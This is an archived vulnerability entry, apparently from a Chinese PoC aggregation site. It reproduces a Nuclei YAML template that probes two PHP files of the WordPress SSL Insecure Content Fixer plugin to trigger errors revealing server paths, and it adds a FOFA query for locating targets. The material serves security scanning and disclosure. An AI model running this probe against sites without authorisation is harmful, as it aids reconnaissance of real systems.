---
title: 'wp-ssl-insecure-content-fixer-fpd: WordPress Plugin SSL Insecure Content Fixer - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Plugin SSL Insecure Content Fixer
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ssl-insecure-content-fixer-fpd.yaml
biupoc_url: https://poc.biu.life/ti/U3k5MITZkAInBJFHjJY5kwbhC21PGxLco012USf8OqZuGPrepm-U1aDfBNEfgydHNu2bxsLHUnCM4Z1Q6IdfSrDiEj41upQ_qfot7FBAlK6gsGcbJ7Pslo9I2SYrFBM0uHSA5yYXdlqab9mRPQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ssl-insecure-content-fixer-fpd.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-ssl-insecure-content-fixer-information-disclosure-2-0-0/
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20258317385
- https://wordpress.org/plugins/ssl-insecure-content-fixer/
- https://www.pluginvulnerabilities.com/2017/01/09/wordpress-plugin-security-review-ssl-insecure-content-fixer/
---

# wp-ssl-insecure-content-fixer-fpd: WordPress Plugin SSL Insecure Content Fixer - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U3k5MITZkAInBJFHjJY5kwbhC21PGxLco012USf8OqZuGPrepm-U1aDfBNEfgydHNu2bxsLHUnCM4Z1Q6IdfSrDiEj41upQ_qfot7FBAlK6gsGcbJ7Pslo9I2SYrFBM0uHSA5yYXdlqab9mRPQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin SSL Insecure Content Fixer
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress SSL Insecure Content Fixer plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-ssl-insecure-content-fixer-fpd

info:
  name: WordPress Plugin SSL Insecure Content Fixer - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress SSL Insecure Content Fixer plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/ssl-insecure-content-fixer/
  metadata:
    max-request: 1
    verified: false
    fofa-query: body="/ssl-insecure-content-fixer/"
  tags: debug,wordpress,fpd,vuln,ssl-insecure-content-fixer,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/ssl-insecure-content-fixer/includes/nonces.php"
      - "{{BaseURL}}/wp-content/plugins/ssl-insecure-content-fixer/nowp/ajax.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "plugins/ssl-insecure-content-fixer")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4a0a004730450221008e1702d56b9b52265681a6e00d08fba95c5d369ef5273be867701fc576ca1a46022033d5b57447c5ec4aba11c0f575dd7c60b947d8d5a27e2a3f4d44a64f397c622b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-ssl-insecure-content-fixer-fpd-wordpress-plugin-ssl-insecure-content-fixer-full-path-di.yaml`](../../pocs/2026/2026_wp-ssl-insecure-content-fixer-fpd-wordpress-plugin-ssl-insecure-content-fixer-full-path-di.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ssl-insecure-content-fixer-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-ssl-insecure-content-fixer-fpd.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-ssl-insecure-content-fixer-information-disclosure-2-0-0/
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20258317385
- https://wordpress.org/plugins/ssl-insecure-content-fixer/
- https://www.pluginvulnerabilities.com/2017/01/09/wordpress-plugin-security-review-ssl-insecure-content-fixer/
